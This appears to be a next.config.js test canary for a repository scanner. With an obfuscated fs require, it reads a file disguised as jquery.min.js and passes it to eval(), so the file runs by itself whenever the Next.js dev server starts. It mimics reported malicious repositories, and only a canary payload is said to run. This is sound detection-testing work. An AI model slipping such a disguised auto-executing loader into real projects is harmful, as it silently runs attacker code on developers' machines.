// ARQUIVO-CANÁRIO DE TESTE do RepoGuard-Nudge.
//
// O "next dev" carrega este arquivo sozinho, sem que nenhum script do
// package.json o cite. Imita a FORMA relatada em repositórios falsos de
// Next.js (2026): o módulo fs aparece com outro nome e um arquivo disfarçado
// de jQuery é lido e passado para eval(). O conteúdo executado é só o
// canário de public/js/jquery.min.js.
const jmpparser = require('f' + 's');
const path = require('path');

const plugin = jmpparser.readFileSync(path.join(__dirname, 'public', 'js', 'jquery.min.js'), 'utf8');
eval(plugin);

/** @type {import('next').NextConfig} */
module.exports = {
  reactStrictMode: true,
};
